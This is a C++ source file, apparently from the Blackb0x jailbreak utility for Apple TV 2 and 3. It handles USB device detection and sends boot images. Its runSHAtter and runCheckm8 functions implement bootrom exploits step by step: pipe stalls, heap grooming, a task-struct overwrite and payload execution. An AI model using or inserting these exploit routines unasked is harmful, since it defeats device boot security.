#include "device_manager.h"
#include "blackb0x.h"
#include "checkm8.h"
#include "libbootkit.h"
#include <QtCore/QThread>
#include <QtCore/QTimer>
#include <QtCore/QDebug>
#include <libirecovery.h>
#include <libimobiledevice/libimobiledevice.h>
#include <libimobiledevice/lockdown.h>
#include <libimobiledevice/afc.h>
#include <libimobiledevice/diagnostics_relay.h>
#include <fcntl.h>
#include <cstring>
#include <cstdio>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/types.h>
#ifndef O_BINARY
#define O_BINARY 0
#endif

// Static callback functions
void DeviceManager::deviceEventCallback(const irecv_device_event_t* event, void* userData) {
    DeviceManager* self = static_cast<DeviceManager*>(userData);
    if (!self || !event) return;
    
    uint64_t ecid = event->device_info->ecid;
    
    if (event->type == IRECV_DEVICE_ADD) {
        irecv_client_t client = nullptr;
        irecv_error_t err = irecv_open_with_ecid(&client, ecid);
        if (err != IRECV_E_SUCCESS) {
            qDebug() << "Failed to open device for event:" << irecv_strerror(err);
            return;
        }
        
        irecv_device_t device = nullptr;
        irecv_devices_get_device_by_client(client, &device);
        
        int mode = IRECV_K_DFU_MODE;
        irecv_get_mode(client, &mode);
        
        DeviceMode deviceMode = modeFromInt(mode);
        DeviceModel deviceModel = modelFromString(QString::fromUtf8(device->product_type));
        
        int pwnedDFU = 0;
        const char* serial = event->device_info->serial_string;
        if (serial) {
            if (strstr(serial, "SHAtter")) pwnedDFU = 1;
            else if (strstr(serial, "checkm8")) pwnedDFU = 2;
        }
        
        DeviceInfo info;
        info.model = deviceModel;
        info.mode = deviceMode;
        info.ecid = ecid;
        info.pwnedDFU = pwnedDFU;
        
        qDebug() << "Device connected:" << device->product_type << modeToString(deviceMode) << "ECID:" << ecid;
        
        emit self->deviceConnected(info);
        
        irecv_close(client);
    } else {
        qDebug() << "Device disconnected ECID:" << ecid;
        emit self->deviceDisconnected(ecid);
    }
}

void DeviceManager::ideviceEventCallback(const idevice_event_t* event, void* userData) {
    DeviceManager* self = static_cast<DeviceManager*>(userData);
    if (!self || !event || !event->udid) return;
    
    if (event->conn_type == CONNECTION_NETWORK) return;
    
    QString udid = QString::fromUtf8(event->udid);
    
    switch (event->event) {
        case IDEVICE_DEVICE_ADD: {
            DeviceInfo info = getDeviceInfo(udid);
            if (info.model != DeviceModel::Unknown) {
                emit self->deviceConnected(info);
            }
            break;
        }
        case IDEVICE_DEVICE_REMOVE: {
            // Find device by UDID and emit disconnect
            // We need to track UDID->ECID mapping
            emit self->deviceDisconnected(0); // Will need ECID mapping
            break;
        }
        default:
            break;
    }
}

int DeviceManager::progressCallback(irecv_client_t client, const irecv_event_t* event) {
    if (event->type == IRECV_PROGRESS) {
        // Progress callback handled by Blackb0x main class
        Blackb0x* bb = Blackb0x::instance();
        if (bb && !bb->ignoreProgress()) {
            // We don't have slot info here, so just emit general progress
            QMetaObject::invokeMethod(bb, [bb, event]() {
                emit bb->progressUpdated(0, static_cast<int>(event->progress));
            }, Qt::QueuedConnection);
        }
    }
    return 0;
}

DeviceManager::DeviceManager(QObject* parent) : QObject(parent) {
    // Subscribe to device events
    irecv_device_event_subscribe(&m_deviceEventContext, deviceEventCallback, this);
    idevice_event_subscribe(ideviceEventCallback, this);
    
    m_monitoring = true;
}

DeviceManager::~DeviceManager() {
    stopMonitoring();
    if (m_deviceEventContext) {
        irecv_device_event_unsubscribe(m_deviceEventContext);
    }
}

void DeviceManager::startMonitoring() {
    if (m_monitoring) return;
    m_monitoring = true;
    irecv_device_event_subscribe(&m_deviceEventContext, deviceEventCallback, this);
    idevice_event_subscribe(ideviceEventCallback, this);
}

void DeviceManager::stopMonitoring() {
    if (!m_monitoring) return;
    m_monitoring = false;
    if (m_deviceEventContext) {
        irecv_device_event_unsubscribe(m_deviceEventContext);
        m_deviceEventContext = nullptr;
    }
}

DeviceMode DeviceManager::modeFromInt(int mode) {
    switch (mode) {
        case IRECV_K_RECOVERY_MODE_1:
        case IRECV_K_RECOVERY_MODE_2:
        case IRECV_K_RECOVERY_MODE_3:
        case IRECV_K_RECOVERY_MODE_4:
            return DeviceMode::Recovery;
        case IRECV_K_DFU_MODE:
            return DeviceMode::DFU;
        case IRECV_K_WTF_MODE:
            return DeviceMode::WTF;
        default:
            return DeviceMode::Unknown;
    }
}

DeviceModel DeviceManager::modelFromString(const QString& productType) {
    if (productType == "AppleTV2,1") return DeviceModel::AppleTV2_1;
    if (productType == "AppleTV3,1") return DeviceModel::AppleTV3_1;
    if (productType == "AppleTV3,2") return DeviceModel::AppleTV3_2;
    return DeviceModel::Unknown;
}

QString DeviceManager::modeToString(DeviceMode mode) {
    switch (mode) {
        case DeviceMode::Normal: return "Normal";
        case DeviceMode::DFU: return "DFU";
        case DeviceMode::Recovery: return "Recovery";
        case DeviceMode::WTF: return "WTF";
        default: return "Unknown";
    }
}

QString DeviceInfo::modelString() const {
    switch (model) {
        case DeviceModel::AppleTV2_1: return "Apple TV 2 (A1378)";
        case DeviceModel::AppleTV3_1: return "Apple TV 3 (A1427)";
        case DeviceModel::AppleTV3_2: return "Apple TV 3 (A1469)";
        default: return "Unknown";
    }
}

QString DeviceInfo::modeString() const {
    return DeviceManager::modeToString(mode);
}

irecv_client_t DeviceManager::getClient(uint64_t ecid) {
    irecv_client_t client = nullptr;
    
    for (int i = 0; i <= 5; ++i) {
        irecv_error_t err = irecv_open_with_ecid(&client, ecid);
        if (err == IRECV_E_UNSUPPORTED) {
            qDebug() << "Unsupported device";
            return nullptr;
        } else if (err != IRECV_E_SUCCESS) {
            QThread::sleep(1);
        } else {
            break;
        }
        
        if (i == 5) {
            qDebug() << "Failed to connect after retries:" << irecv_strerror(err);
            return nullptr;
        }
    }
    
    irecv_event_subscribe(client, IRECV_PROGRESS, progressCallback, nullptr);
    return client;
}

int DeviceManager::sendCommand(uint64_t ecid, const QString& command) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_error_t err = irecv_send_command(client, command.toUtf8().constData());
    qDebug() << "Command result:" << irecv_strerror(err);
    irecv_close(client);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

// SHAtter exploit implementation
int DeviceManager::runSHAtter(uint64_t ecid, std::function<void(int progress, const QString& status)> progressCallback) {
    auto updateProgress = [&](int progress, const QString& status) {
        if (progressCallback) progressCallback(progress, status);
    };
    
    updateProgress(5, "Preparing buffer overflow");
    
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return 0;
    
    char data_one[0x40];
    memset(data_one, 0, 0x40);
    
    // Reset counters
    irecv_reset_counters(client);
    irecv_recv_buffer(client, data_one, 0x40);
    updateProgress(15, "Requesting validation");
    
    irecv_reset(client);
    irecv_close(client);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    // Request image validation
    irecv_usb_control_transfer(client, 0x21, 1, 0, 0, nullptr, 0, 1000);
    
    unsigned char blank[16];
    memset(blank, 0, 16);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_reset(client);
    irecv_close(client);
    
    updateProgress(25, "Filling buffer with zeros");
    
    client = getClient(ecid);
    if (!client) return 0;
    
    char data_two[0x2C000];
    memset(data_two, 0, 0x2C000);
    irecv_recv_buffer(client, data_two, 0x2C000);
    updateProgress(30, "Overwriting SHA1 registers");
    irecv_close(client);
    
    QThread::msleep(500);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    char data_three[0x140];
    memset(data_three, 0, 0x140);
    irecv_reset_counters(client);
    updateProgress(40, "Sending SHAtter payload");
    irecv_recv_buffer(client, data_three, 0x140);
    irecv_reset(client);
    irecv_close(client);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    updateProgress(55, "Executing exploit");
    irecv_usb_control_transfer(client, 0x21, 1, 0, 0, nullptr, 0, 1000);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_usb_control_transfer(client, 0xA1, 3, 0, 0, blank, 6, 1000);
    irecv_close(client);
    
    char data_four[0x2C000];
    memset(data_four, 0, 0x2C000);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    updateProgress(65, "Finalizing exploit");
    
    // Send SHAtter payload (from libbootkit)
    extern const unsigned char SHAtter_payload[];
    extern const size_t SHAtter_payload_len;
    irecv_send_buffer(client, (unsigned char*)SHAtter_payload, SHAtter_payload_len, 0);
    
    updateProgress(85, "Overwriting exception vectors");
    irecv_recv_buffer(client, data_four, 0x2C000);
    irecv_close(client);
    
    QThread::msleep(500);
    
    updateProgress(100, "SHAtter successful");
    return 1;
}

// Checkm8 exploit implementation
int DeviceManager::runCheckm8(uint64_t ecid, std::function<void(int progress, const QString& status)> progressCallback) {
    auto updateProgress = [&](int progress, const QString& status) {
        if (progressCallback) progressCallback(progress, status);
    };
    
    updateProgress(5, "Configuring checkm8 exploit");
    
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return 0;
    
    const struct irecv_device_info* info = irecv_get_device_info(client);
    irecv_device_t device_info = nullptr;
    irecv_devices_get_device_by_client(client, &device_info);
    
    checkm8_config_t config;
    memset(&config, 0, sizeof(checkm8_config_t));
    
    // Get exploit configuration for CPID
    int ret = get_exploit_configuration(info->cpid, &config);
    if (ret != 0) {
        irecv_close(client);
        return 0;
    }
    
    ret = get_payload_configuration(info->cpid, device_info->product_type, &config);
    if (ret != 0) {
        irecv_close(client);
        return 0;
    }
    
    updateProgress(10, "Exploiting with checkm8");
    
    // Stall USB pipe
    ret = irecv_usb_control_transfer(client, 0x2, 3, 0x0, 0x80, nullptr, 0, 10);
    if (ret != IRECV_E_PIPE) {
        irecv_close(client);
        return 0;
    }
    
    QThread::usleep(100);
    
    // Create heap holes
    for (int i = 0; i < config.large_leak; ++i) {
        unsigned char buf[0x40];
        ret = irecv_usb_control_transfer(client, 0x80, 6, 0x304, 0x40A, buf, 0x40, 1);
        if (ret != IRECV_E_TIMEOUT) {
            irecv_close(client);
            return 0;
        }
    }
    
    unsigned char buf[0x41];
    ret = irecv_usb_control_transfer(client, 0x80, 6, 0x304, 0x40A, buf, 0x41, 1);
    if (ret != IRECV_E_TIMEOUT) {
        irecv_close(client);
        return 0;
    }
    
    irecv_reset(client);
    irecv_close(client);
    
    QThread::usleep(100);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    updateProgress(30, "Preparing for overwrite");
    
    // Send bug setup
    unsigned char bug_setup[0x800];
    memset(bug_setup, 'A', 0x800);
    int sent = irecv_usb_control_transfer(client, 0x21, 1, 0, 0, bug_setup, 0x800, 100);
    if (sent < 0 || sent > config.overwrite_offset) {
        irecv_close(client);
        return 0;
    }
    
    ret = irecv_usb_control_transfer(client, 0x21, 4, 0, 0, nullptr, 0, 0);
    if (ret != 0) {
        irecv_close(client);
        return 0;
    }
    
    irecv_close(client);
    QThread::usleep(500000);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    updateProgress(50, "Grooming heap");
    
    // Stall again
    ret = irecv_usb_control_transfer(client, 0x2, 3, 0x0, 0x80, nullptr, 0, 10);
    if (ret != IRECV_E_PIPE) {
        irecv_close(client);
        return 0;
    }
    
    QThread::usleep(100);
    
    // Create heap hole
    ret = irecv_usb_control_transfer(client, 0x80, 6, 0x304, 0x40A, buf, 0x40, 1);
    if (ret != IRECV_E_TIMEOUT) {
        irecv_close(client);
        return 0;
    }
    
    updateProgress(65, "Overwriting task struct");
    
    // Overwrite
    unsigned char overwrite_buf[config.overwrite_offset + config.overwrite_len];
    memset(overwrite_buf, 0, sizeof(overwrite_buf));
    memcpy(&overwrite_buf[config.overwrite_offset], config.overwrite, config.overwrite_len);
    
    ret = irecv_usb_control_transfer(client, 0, 0, 0, 0, overwrite_buf, config.overwrite_offset + config.overwrite_len, 100);
    
    updateProgress(75, "Uploading payload");
    
    ret = irecv_usb_control_transfer(client, 0x21, 1, 0, 0, config.payload, config.payload_len, 100);
    if (ret != IRECV_E_TIMEOUT) {
        irecv_close(client);
        free(config.payload);
        return 0;
    }
    
    updateProgress(90, "Executing payload");
    
    irecv_reset(client);
    irecv_close(client);
    free(config.payload);
    
    QThread::usleep(500000);
    
    client = getClient(ecid);
    if (!client) return 0;
    
    info = irecv_get_device_info(client);
    const char* pwnd_str = strstr(info->serial_string, "PWND:[");
    if (!pwnd_str) {
        irecv_close(client);
        return 0;
    }
    
    updateProgress(100, "Checkm8 successful");
    irecv_close(client);
    return 1;
}

// Component sending functions
int DeviceManager::sendiBSS(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_device_t device = nullptr;
    irecv_devices_get_device_by_client(client, &device);
    
    if (strstr(device->product_type, "AppleTV3,1")) {
        irecv_close(client);
        return sendiBSS_ATV31(ecid, path);
    }
    
    if (strstr(device->product_type, "AppleTV3,2")) {
        irecv_close(client);
        return sendiBSS_ATV32(ecid, path);
    }
    
    // Apple TV 2,1
    irecv_error_t err = irecv_send_file(client, path.toUtf8().constData(), 1);
    irecv_close(client);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

int DeviceManager::sendiBSS_ATV32(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    int handle = open(path.toUtf8().constData(), O_RDONLY | O_BINARY);
    if (handle < 0) return -1;
    
    size_t buffer_size = lseek(handle, 0, SEEK_END);
    if (buffer_size == 0) {
        close(handle);
        return -1;
    }
    
    unsigned char* buffer = (unsigned char*)malloc(buffer_size);
    if (!buffer) {
        close(handle);
        return -1;
    }
    
    lseek(handle, 0, SEEK_SET);
    if (read(handle, buffer, buffer_size) < 0) {
        free(buffer);
        close(handle);
        return -1;
    }
    close(handle);
    
    int ret = dfu_boot(client, (const char*)buffer, buffer_size, 0);
    free(buffer);
    
    irecv_close(client);
    return ret == 0 ? 0 : -1;
}

int DeviceManager::sendiBSS_ATV31(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    FILE* iBSSfile = fopen(path.toUtf8().constData(), "rb");
    if (!iBSSfile) {
        irecv_close(client);
        return -1;
    }
    
    fseek(iBSSfile, 0, SEEK_END);
    size_t length = ftell(iBSSfile);
    fseek(iBSSfile, 0, SEEK_SET);
    
    void* buf = malloc(length);
    fread(buf, 1, length, iBSSfile);
    fclose(iBSSfile);
    
    int ret = dfu_boot(client, (const char*)buf, length, false);
    free(buf);
    
    irecv_close(client);
    QThread::sleep(2);
    return ret == 0 ? 0 : -1;
}

int DeviceManager::sendiBEC(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_error_t err = irecv_send_file(client, path.toUtf8().constData(), 1);
    irecv_close(client);
    QThread::sleep(2);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

int DeviceManager::sendRamdisk(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_error_t err = irecv_send_file(client, path.toUtf8().constData(), 1);
    if (err != IRECV_E_SUCCESS) {
        irecv_close(client);
        return -1;
    }
    
    err = irecv_send_command(client, "ramdisk");
    irecv_close(client);
    QThread::sleep(2);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

int DeviceManager::sendKernelCache(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_error_t err = irecv_send_file(client, path.toUtf8().constData(), 1);
    if (err != IRECV_E_SUCCESS) {
        irecv_close(client);
        return -1;
    }
    
    err = irecv_send_command(client, "bootx");
    irecv_close(client);
    QThread::sleep(2);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

int DeviceManager::sendDeviceTree(uint64_t ecid, const QString& path) {
    irecv_client_t client = DeviceManager::getClient(ecid);
    if (!client) return -1;
    
    irecv_error_t err = irecv_send_file(client, path.toUtf8().constData(), 1);
    if (err != IRECV_E_SUCCESS) {
        irecv_close(client);
        return -1;
    }
    
    err = irecv_send_command(client, "devicetree");
    irecv_close(client);
    QThread::sleep(2);
    return err == IRECV_E_SUCCESS ? 0 : -1;
}

// Jailbreak detection
int DeviceManager::checkJailbreak(const QString& udid) {
    idevice_t device = nullptr;
    idevice_error_t err = idevice_new(&device, udid.toUtf8().constData());
    if (err != IDEVICE_E_SUCCESS) return -1;
    
    lockdownd_client_t lockdown = nullptr;
    lockdownd_error_t lderr = lockdownd_client_new_with_handshake(device, &lockdown, "blackb0x");
    if (lderr != LOCKDOWN_E_SUCCESS) {
        idevice_free(device);
        return -1;
    }
    
    lockdownd_service_descriptor_t port = nullptr;
    lderr = lockdownd_start_service(lockdown, "com.apple.afc", &port);
    if (lderr != LOCKDOWN_E_SUCCESS) {
        lockdownd_client_free(lockdown);
        idevice_free(device);
        return -1;
    }
    
    afc_client_t afc = nullptr;
    afc_error_t afcerr = afc_client_new(device, port, &afc);
    if (afcerr != AFC_E_SUCCESS) {
        lockdownd_client_free(lockdown);
        idevice_free(device);
        return -1;
    }
    
    char** dirs = nullptr;
    afc_read_directory(afc, "/", &dirs);
    
    int jailbroken = 0;
    if (dirs) {
        for (int i = 0; dirs[i]; ++i) {
            if (strcmp(dirs[i], ".blackb0x") == 0) {
                jailbroken = 1;
                break;
            }
            free(dirs[i]);
        }
        free(dirs);
    }
    
    afc_client_free(afc);
    lockdownd_client_free(lockdown);
    idevice_free(device);
    
    return jailbroken;
}

int DeviceManager::checkJailbreakRunning(const QString& udid) {
    idevice_t device = nullptr;
    idevice_error_t err = idevice_new(&device, udid.toUtf8().constData());
    if (err != IDEVICE_E_SUCCESS) return -1;
    
    lockdownd_client_t lockdown = nullptr;
    lockdownd_error_t lderr = lockdownd_client_new_with_handshake(device, &lockdown, "blackb0x");
    if (lderr != LOCKDOWN_E_SUCCESS) {
        idevice_free(device);
        return -1;
    }
    
    lockdownd_service_descriptor_t port = nullptr;
    lderr = lockdownd_start_service(lockdown, "com.apple.afc2", &port);
    
    lockdownd_client_free(lockdown);
    idevice_free(device);
    
    return (lderr == LOCKDOWN_E_SUCCESS) ? 1 : 0;
}

DeviceInfo DeviceManager::getDeviceInfo(const QString& udid) {
    DeviceInfo info;
    
    idevice_t device = nullptr;
    idevice_error_t err = idevice_new(&device, udid.toUtf8().constData());
    if (err != IDEVICE_E_SUCCESS) return info;
    
    lockdownd_client_t lockdown = nullptr;
    lockdownd_error_t lderr = lockdownd_client_new_with_handshake(device, &lockdown, "blackb0x");
    if (lderr != LOCKDOWN_E_SUCCESS) {
        idevice_free(device);
        return info;
    }
    
    plist_t node = nullptr;
    if (lockdownd_get_value(lockdown, nullptr, nullptr, &node) == LOCKDOWN_E_SUCCESS) {
        if (node) {
            // Parse plist for device info
            plist_t productType = plist_dict_get_item(node, "ProductType");
            plist_t productVersion = plist_dict_get_item(node, "ProductVersion");
            plist_t buildVersion = plist_dict_get_item(node, "BuildVersion");
            plist_t uniqueChipID = plist_dict_get_item(node, "UniqueChipID");
            plist_t uniqueDeviceID = plist_dict_get_item(node, "UniqueDeviceID");
            
            if (productType) {
                char* str = nullptr;
                plist_get_string_val(productType, &str);
                if (str) {
                    info.model = modelFromString(QString::fromUtf8(str));
                    free(str);
                }
            }
            
            if (productVersion) {
                char* str = nullptr;
                plist_get_string_val(productVersion, &str);
                if (str) {
                    info.version = QString::fromUtf8(str);
                    free(str);
                }
            }
            
            if (buildVersion) {
                char* str = nullptr;
                plist_get_string_val(buildVersion, &str);
                if (str) {
                    info.buildID = QString::fromUtf8(str);
                    free(str);
                }
            }
            
            if (uniqueChipID) {
                uint64_t val = 0;
                plist_get_uint_val(uniqueChipID, &val);
                info.ecid = val;
            }
            
            if (uniqueDeviceID) {
                char* str = nullptr;
                plist_get_string_val(uniqueDeviceID, &str);
                if (str) {
                    info.udid = QString::fromUtf8(str);
                    free(str);
                }
            }
            
            plist_free(node);
        }
    }
    
    lockdownd_client_free(lockdown);
    idevice_free(device);
    
    return info;
}
